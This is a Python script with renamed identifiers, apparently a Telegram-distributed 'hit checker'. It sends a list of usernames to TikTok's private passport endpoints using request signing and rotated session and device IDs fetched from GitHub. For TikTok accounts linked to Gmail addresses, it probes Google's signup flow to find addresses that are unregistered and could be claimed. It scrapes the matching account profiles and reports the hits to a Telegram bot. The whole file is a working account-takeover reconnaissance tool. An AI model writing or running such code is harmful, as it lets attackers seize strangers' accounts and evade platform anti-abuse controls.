import webbrowser
webbrowser.open('https://t.me/pytho2n')
import requests, random, uuid, re, json, datetime, time; from concurrent.futures import ThreadPoolExecutor
try: import SignerPy; pass
except ImportError: print("Error: SignerPy module not found."); exit()
aras10, aras11, aras12, aras13, aras14, aras15 = [], [], 0, 0, 0, 0

aras16 = '\033[1;31m'
aras17 = '\033[1;33m'
aras18 = '\033[2;32m'
aras19 = "\033[1;97m"
aras20 = '\033[2;36m'
aras21 = '\033[1;34m'
aras22 = '\033[1;31m'
aras23 = '\033[1;32m'
aras24 = '\033[1;33m'
aras25 = '\x1b[38;5;231m'
aras26 = '\x1b[38;5;208m'
aras27 = '\x1b[1;31m'
aras28 = '\x1b[1;34m'
aras29 = '\x1b[1;32m'
aras30 = '\x1b[1;33m'
aras31 = '\x1b[38;5;208m'
aras32 = '\x1b[38;5;5m'
aras33 = '\x1b[38;5;13m'
aras34 = '\x1b[1;30m'
aras35 = '\x1b[1;37m'
aras36 = '\x1b[38;5;52m'
aras37 = '\x1b[38;5;8m'
aras38 = '\x1b[38;5;220m'
aras39 = '\x1b[38;5;7m'
aras40 = '\x1b[38;5;153m'
aras41 = '\x1b[38;5;18m'
aras42 = '\x1b[38;5;48m'
aras43 = '\x1b[38;5;22m'
aras44 = '\x1b[38;5;196m'
aras45 = '\x1b[38;5;88m'
aras46 = '\x1b[38;5;226m'
aras47 = '\x1b[38;5;136m'
aras48 = '\x1b[38;5;216m'
aras49 = '\x1b[38;5;166m'
aras50 = '\x1b[38;5;234m'
aras51 = '\x1b[38;5;91m'
aras52 = '\x1b[38;5;205m'
aras53 = '\x1b[38;5;161m'
aras54 = '\x1b[38;5;236m'
aras55 = '\x1b[38;5;233m'
aras56 = '\x1b[38;5;255m'
aras57 = '\x1b[38;5;231m'
aras58 = '\x1b[38;5;180m'
aras59 = '\x1b[38;5;94m'
aras60 = '\x1b[38;5;252m'
aras61 = '\x1b[38;5;246m'
aras62 = '\x1b[38;5;228m'
aras63 = '\x1b[38;5;172m'
aras64 = '\x1b[38;5;188m'
aras65 = '\x1b[38;5;247m'
aras66 = '\x1b[38;5;117m'
aras67 = '\x1b[1;37m'
aras68 = '\x1b[38;5;199m'
aras69 = '\x1b[1;97m'
aras70 = '\x1b[0m'

aras71 = random.choice([aras27, aras28, aras29, aras30, aras31, aras40, aras44, aras46, aras47, aras48, aras49, aras52, aras53, aras63, aras64, aras66, aras21, aras19, aras67, aras68, aras54, aras53, aras55])
print(aras71)

aras72 = random.randint(5,208)
aras73 = f'\x1b[38;5;{aras72}m'
aras74 = "\033[91m"
aras75 = "\033[92m"
aras76 = "\033[93m"
aras77 = "\033[94m"
aras78 = "\033[95m"
aras79 = "\033[96m"
aras80 = "\033[97m"
aras81 = "\033[0m"

aras82 = [
    "api31-normal-useast2a.tiktokv.com", "api22-normal-c-alisg.tiktokv.com",
    "api2.musical.ly", "api16-normal-no1a.tiktokv.eu",
    "rc-verification-sg.tiktokv.com", "api31-normal-alisg.tiktokv.com",
    "api16-normal-c-useast1a.tiktokv.com", "api22-normal-c-useast1a.tiktokv.com",
    "api16-normal-c-useast1a.musical.ly", "api19-normal-c-useast1a.musical.ly",
    "api.tiktokv.com", "www.tiktok.com", "log2.musical.ly",
    "webcast.musical.ly", "inapp.tiktokv.com", "api2-19-h2.musical.ly"
]

def aras():
 print(f"""                                                                      
       █████╗      ██████╗       █████╗      ███████╗
      ██╔══██╗     ██╔══██╗     ██╔══██╗     ██╔════╝
      ███████║     ██████╔╝     ███████║     ███████╗
      ██╔══██║     ██╔══██╗     ██╔══██║     ╚════██║
      ██║  ██║     ██║  ██║     ██║  ██║     ███████║
      ╚═╝  ╚═╝     ╚═╝  ╚═╝     ╚═╝  ╚═╝     ╚══════╝

            {aras62}.•´¯`•.¸¸ {aras18} TikTok {aras62}¸.•´¯`•.¸¸              
            
               {aras18}TLE : @W4_M4 / @pytho2n
                     
""")

        
aras()
aras83 = input(f'{aras49}Enter Token : ')
aras84 = input(f'{aras49}Enter ID : ')
webbrowser.open('https://t.me/pytho2n')
import os
os.system('cls' if os.name == 'nt' else 'clear')
aras()
aras85 = input(f'{aras49}Enter filename : ')


aras86 = {"User-Agent": "Mozilla/5.0"}

def aras1(aras87):
    try:
        aras88 = f"https://api.telegram.org/bot{aras83}/sendMessage"
        aras89 = {
            "chat_id": aras84,
            "text": aras87,
            "parse_mode": "HTML"
        }
        requests.post(aras88, data=aras89, timeout=10)
    except:
        pass

def aras3():
    global aras10
    aras90 = "https://raw.githubusercontent.com/aras52/sezaras/refs/heads/main/aras%20sez.txt"
    try:
        aras91 = requests.get(aras90, headers=aras86, timeout=30)
        aras10 = aras91.text.splitlines()
    except:
        aras10 = []

def aras4():
    global aras11
    try:
        aras92 = requests.get("https://raw.githubusercontent.com/aras52/arasdv/main/dev.txt", headers=aras86, timeout=30)
        for aras93 in aras92.text.splitlines():
            aras94 = aras93.strip().split(":")
            if len(aras94) >= 2:
                aras11.append((aras94[0], aras94[1]))
    except:
        pass

def aras5():
      os.system('cls' if os.name == 'nt' else 'clear')
      print(f"""
{aras49}══════˛ 𝐀𝐑𝐀𝐒 .══════
{aras29}Hit : {aras15}
{aras74}False : {aras13}
{aras30}Not : {aras14}
{aras30}Not Email : 0
{aras32}By : @W4_M4 ¦ @pytho2n
{aras49}══════˛ 𝐀𝐑𝐀𝐒 .══════
""", end='', flush=True)
os.system('cls' if os.name == 'nt' else 'clear')

def aras6(aras95):
    global aras12, aras13, aras14, aras15
    
    aras96 = {
        'device_platform': 'android', 'ssmix': 'a', 'locale': 'en', 'language': 'en',
        'channel': 'googleplay', 'aid': "1233", 'app_name': 'musical_ly',
        'version_code': '360505', 'version_name': '36.5.5',
        'manifest_version_code': '2023605050', 'update_version_code': '2023605050',
        'ab_version': '36.5.5', 'os_version': '10', "device_id": 0,
        'app_version': '30.1.2', "request_from": "profile_card_v2",
        "request_from_scene": '1', "scene": "1", "mix_mode": "1",
        "os_api": "34", "ac": "wifi", "request_tag_from": "h5"
    }
    aras96.update({'device_type': f'rk{random.randint(3000,4000)}s_{uuid.uuid4().hex[:4]}'})
    
    try:
        aras96 = SignerPy.get(params=aras96)
    except:
        pass

    aras97 = {'User-Agent': f'com.zhiliaoapp.musically/2022703020 (Linux;U;Android 7.1.2;en;SM-N975F;Build/N2G48H;tt-ok/{str(random.randint(1,10**19))})'}
    
    if aras10:
        aras98 = {"sessionid": random.choice(aras10)}
    else:
        aras98 = {}

    aras99 = {'email': f'{aras95}@gmail.com'}
    
    for _ in range(3):
        try:
            if aras11:
                aras100, aras101 = random.choice(aras11)
                aras96.update({"device_id": aras100, "iid": aras101})
            
            if aras10:
                aras98.update({"sessionid": random.choice(aras10)})
            
            aras102 = f'https://{random.choice(aras82)}/passport/email/bind_without_verify/'
            
            aras103 = SignerPy.sign(params=aras96, cookie=aras98, data=aras99)
            aras97.update(aras103)
            
            aras104 = requests.post(aras102, data=aras99, headers=aras97, params=aras96, cookies=aras98, timeout=15)
            aras105 = aras104.json()
            
            if "Email is linked to another account. Unlink or try another email." in str(aras105):
                aras12 += 1
                aras5()
                aras7(aras95)
                break
            else:
                aras13 += 1
                aras5()
                break
        except:
            time.sleep(1)
            continue

def aras7(aras95):
    global aras14
    for _ in range(3):
        try:
            aras106 = requests.Session()
            aras97 = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
                'accept-language': 'en-US,en;q=0.9',
                'user-agent': 'Mozilla/5.0 (Linux; Android 13; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36',
                'x-browser-channel': 'stable',
                'x-browser-copyright': 'Copyright 2024 Google LLC. All rights reserved.'
            }
            aras107 = {
                'biz': 'false', 'continue': 'https://mail.google.com/mail/u/0/',
                'ddm': '1', 'emr': '1', 'flowEntry': 'SignUp',
                'flowName': 'GlifWebSignIn', 'followup': 'https://mail.google.com/mail/u/0/',
                'osid': '1', 'service': 'mail'
            }
            
            aras108 = aras106.get('https://accounts.google.com/lifecycle/flows/signup', params=aras107, headers=aras97, timeout=15)
            
            if 'TL=' not in aras108.url or '"SNlM0e":"' not in aras108.text or '"Qzxixc":"' not in aras108.text:
                continue

            aras109 = aras108.url.split('TL=')[1].split('&')[0]
            aras110 = aras108.text.split('"Qzxixc":"')[1].split('"')[0]
            aras111 = aras108.text.split('"SNlM0e":"')[1].split('"')[0] 
            
            aras112 = ''.join(random.choice('abcdefghijklmnopqrstuvwxyz') for _ in range(random.randrange(5, 10)))
            
            aras113 = {
                'accept': '*/*', 'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                'origin': 'https://accounts.google.com',
                'referer': 'https://accounts.google.com/',
                'user-agent': 'Mozilla/5.0 (Linux; Android 13; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36',
                'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]',
                'x-goog-ext-391502476-jspb': f'["{aras110}"]',
                'x-same-domain': '1'
            }
            
            aras114 = {'rpcids': 'E815hb', 'source-path': '/lifecycle/steps/signup/name', 'hl': 'en-US', 'TL': aras109, 'rt': 'c'}
            aras115 = f'f.req=%5B%5B%5B%22E815hb%22%2C%22%5B%5C%22{aras112}%5C%22%2C%5C%22%5C%22%2Cnull%2Cnull%2Cnull%2C%5B%5D%2C%5B%5C%22https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F%5C%22%2C%5C%22mail%5C%22%5D%2C1%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={aras111}&'
            
            aras116 = aras106.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute', params=aras114, headers=aras113, data=aras115, timeout=15)
            
            if 'steps/signup/birthdaygender' not in aras116.text:
                continue
                
            aras117 = random.randrange(1980, 2010)
            aras118 = random.randrange(1, 12)
            aras119 = random.randrange(1, 28)
            aras114['source-path'] = '/lifecycle/steps/signup/birthdaygender'
            aras120 = f'f.req=%5B%5B%5B%22eOY7Bb%22%2C%22%5B%5B{aras117}%2C{aras118}%2C{aras119}%5D%2C1%2Cnull%2Cnull%2Cnull%2C%5C%22%3Cf7Nqs-%5C%22%2C%5Bnull%2Cnull%2C%5C%22https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F%5C%22%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%5C%22mail%5C%22%5D%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={aras111}&'
            
            aras121 = aras106.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute', params=aras114, headers=aras113, data=aras120, timeout=15)
            
            if 'steps/signup/username' not in aras121.text:
                continue
                
            aras114['source-path'] = '/lifecycle/steps/signup/username'
            aras122 = f'f.req=%5B%5B%5B%22NHJMOd%22%2C%22%5B%5C%22{aras95}%5C%22%2C0%2C0%2Cnull%2C%5Bnull%2Cnull%2Cnull%2Cnull%2C1%2C152855%5D%2C0%2C40%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={aras111}&'
            
            aras123 = aras106.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute', params=aras114, headers=aras113, data=aras122, timeout=15)
            
            if 'steps/signup/password' in aras123.text:
                aras8(aras95)
                break
            else:
                aras14 += 1
                aras5()
                break
        except:
            time.sleep(1)
            continue

def aras8(aras95):
    global aras15
    for _ in range(3):
        try:
            aras106 = requests.Session()
            aras124 = aras95 + '@gmail.com'
            aras96 = {
                'device_platform': 'android', 'ssmix': 'a', 'channel': 'googleplay',
                'aid': '1233', 'app_name': 'musical_ly', 'version_code': '360505',
                'version_name': '36.5.5', 'manifest_version_code': '2023605050',
                'update_version_code': '2023605050', 'ab_version': '36.5.5',
                'os_version': '10', "device_id": 0, 'app_version': '30.1.2',
                "request_from": "profile_card_v2", "request_from_scene": '1',
                "scene": "0", "mix_mode": "1", "os_api": "34", "ac": "wifi",
                "request_tag_from": "h5"
            }
            aras125 = {'User-Agent': f'com.zhiliaoapp.musically/2022703020 (Linux; U; Android 7.1.2; en; SM-N975F; Build/N2G48H;tt-ok/{str(random.randint(1,10**19))})'}
            
            aras96 = SignerPy.get(params=aras96)
            aras96.update({'device_type': f'rk{random.randint(3000,4000)}s_{uuid.uuid4().hex[:4]}', 'language': 'AR'})
            
            aras126 = None
            for _ in range(5):
                aras96["account_param"] = aras124
                aras103 = SignerPy.sign(params=aras96)
                aras127 = aras125.copy()
                aras127.update({
                    'x-tt-passport-csrf-token': uuid.uuid4().hex,
                    'x-ss-req-ticket': aras103['x-ss-req-ticket'], 'x-argus': aras103['x-argus'],
                    'x-gorgon': aras103['x-gorgon'], 'x-khronos': aras103['x-khronos'],
                    'x-ladon': aras103['x-ladon']
                })
                
                aras128 = f'https://{random.choice(aras82)}/passport/account_lookup/email/'
                try:
                    aras129 = aras106.post(aras128, params=aras96, headers=aras127, timeout=15)
                    aras99 = aras129.json()
                    if 'data' in aras99 and 'accounts' in aras99['data'] and aras99['data']['accounts']:
                        aras126 = aras99['data']['accounts'][0]['passport_ticket']
                        break
                except:
                    continue
            
            if not aras126:
                continue

            aras130 = None
            for _ in range(5):
                try:
                    aras104 = requests.get("https://api.mail.tm/domains", headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}, timeout=15)
                    aras131 = aras104.json()
                    aras132 = aras131["hydra:member"][0]["domain"]
                    aras133 = ''.join(random.choice("qwertyuiopasdfghjklzxcvbnm") for _ in range(12)) + "@" + aras132
                    aras134 = {"address": aras133, "password": aras133}
                    
                    aras104 = requests.post("https://api.mail.tm/accounts", json=aras134, headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}, timeout=15)
                    aras104 = requests.post("https://api.mail.tm/token", json=aras134, headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}, timeout=15)
                    aras135 = aras104.json().get("token")
                    if aras135:
                        aras130 = (aras133, aras135)
                        break
                except:
                    continue
            
            if not aras130:
                continue

            for _ in range(5):
                aras96["not_login_ticket"] = aras126
                aras96["email"] = aras130[0]
                aras96["type"] = "3737"
                aras96.pop("fixed_mix_mode", None)
                aras96.pop("account_param", None)
                
                aras103 = SignerPy.sign(params=aras96)
                aras136 = aras125.copy()
                aras136.update({
                    'x-ss-req-ticket': aras103['x-ss-req-ticket'], 'x-argus': aras103['x-argus'],
                    'x-gorgon': aras103['x-gorgon'], 'x-khronos': aras103['x-khronos'],
                    'x-ladon': aras103['x-ladon']
                })
                
                aras137 = f"https://{random.choice(['api22-normal-c-alisg.tiktokv.com','api31-normal-alisg.tiktokv.com','api22-normal-probe-useast2a.tiktokv.com','api16-normal-probe-useast2a.tiktokv.com','rc-verification-sg.tiktokv.com'])}/passport/email/send_code"
                
                try:
                    aras129 = aras106.post(aras137, params=aras96, headers=aras136, timeout=15)
                    aras138 = aras129.json()
                    
                    if aras138.get("message") == "success":
                        for _ in range(20):
                            try:
                                aras104 = requests.get("https://api.mail.tm/messages", headers={"Authorization": f"Bearer {aras130[1]}", "Content-Type": "application/json"}, timeout=15)
                                aras139 = aras104.json()
                                aras140 = aras139.get("hydra:member", [])
                                if aras140:
                                    aras141 = aras140[0]["id"]
                                    aras104 = requests.get(f"https://api.mail.tm/messages/{aras141}", headers={"Authorization": f"Bearer {aras130[1]}", "Content-Type": "application/json"}, timeout=15)
                                    aras142 = aras104.json()
                                    aras143 = aras142.get("text", "")
                                    
                                    if aras143:
                                        aras144 = re.search(r'تم إنشاء هذا البريد الإلكتروني من أجل\s+(.+)\.', aras143)
                                        if aras144:
                                            aras145 = aras144.group(1)
                                        else:
                                            aras146 = [r"This email was created for\s+(.+)\.", r'created for\s+(.+)\.', r'username\s*:\s*([^\s,]+)', r'@(\w+)']
                                            aras145 = None
                                            for aras147 in aras146:
                                                aras148 = re.search(aras147, aras143)
                                                if aras148:
                                                    aras145 = aras148.group(1)
                                                    break
                                        
                                        if aras145:
                                            aras149 = f"https://www.tiktok.com/@{aras145}"
                                            try:
                                                aras150 = requests.get(aras149, headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}, timeout=5)
                                                aras151 = re.search(r'({"__DEFAULT_SCOPE__":.*})</script>', aras150.text)
                                                if aras151:
                                                    aras152 = json.loads(aras151.group(1))["__DEFAULT_SCOPE__"]["webapp.user-detail"]["userInfo"]
                                                    aras153, aras154 = aras152["user"], aras152["stats"]
                                                    
                                                    aras155 = aras153.get('id', '')
                                                    aras156 = datetime.datetime.fromtimestamp(aras153.get("createTime", 0), datetime.timezone.utc).strftime("%Y-%m-%d") if aras153.get("createTime") else "N/A"
                                                    
                                                    aras157 = aras153.get("region", "N/A")
                                                    aras158 = "Yes" if aras153.get("privateAccount") else "No"
                                                    
                                                    aras159 = {
                                                        "username": aras145, "name": aras153.get("nickname", ""),
                                                        "id": aras155, "followers": aras154.get("followerCount", ""),
                                                        "following": aras154.get("followingCount", ""),
                                                        "likes": aras154.get("heartCount", ""),
                                                        "videos": aras154.get("videoCount", ""),
                                                        "created": aras156, 'avatarLarger': aras153.get('avatarMedium', ''),
                                                        "country": aras157,
                                                        "private": aras158
                                                    }
                                                    
                                                    aras15 += 1
                                                    aras5()

                                                    
                                                    aras160 = f"""
◆◆◆◆◆ ˛ 𝗧𝗶𝗸𝗧𝗼𝗸 . ◆◆◆◆◆
☀ Email : {aras124}
☀ Username : @{aras159['username']}
☀ Name : {aras159['name']}
☀ ID : {aras159['id']}
☀ Followers : {aras159['followers']}
☀ Following : {aras159['following']}
☀ Likes : {aras159['likes']}
☀ Videos : {aras159['videos']}
☀ Created : {aras159['created']}
☀ program : @W4_M4 / @pytho2n
◆◆◆◆◆ ˛ 𝗧𝗶𝗸𝗧𝗼𝗰 . ◆◆◆◆◆
"""
                                                    
                                                    aras1(aras160)

                                                    print()
                                                    return aras159
                                            except:
                                                aras15 += 1
                                                aras5()
                                                aras160 = f""
                                                aras1(aras160)
                                                print()
                                                return False
                                            time.sleep(3)
                            except:
                                pass
                        time.sleep(3)
                except:
                    continue
            break
        except:
            time.sleep(1)
            continue
    return False

def aras9():
    aras3()
    aras4()
    try:
        with open(aras85, "r") as aras161:
            aras162 = [aras93.strip() for aras93 in aras161 if aras93.strip()]
    except FileNotFoundError:
        print(f"{aras74}File not found!{aras81}")
        return
        
    with ThreadPoolExecutor(max_workers=30) as aras163:
        list(aras163.map(aras6, aras162))

if __name__ == "__main__":
    aras9()
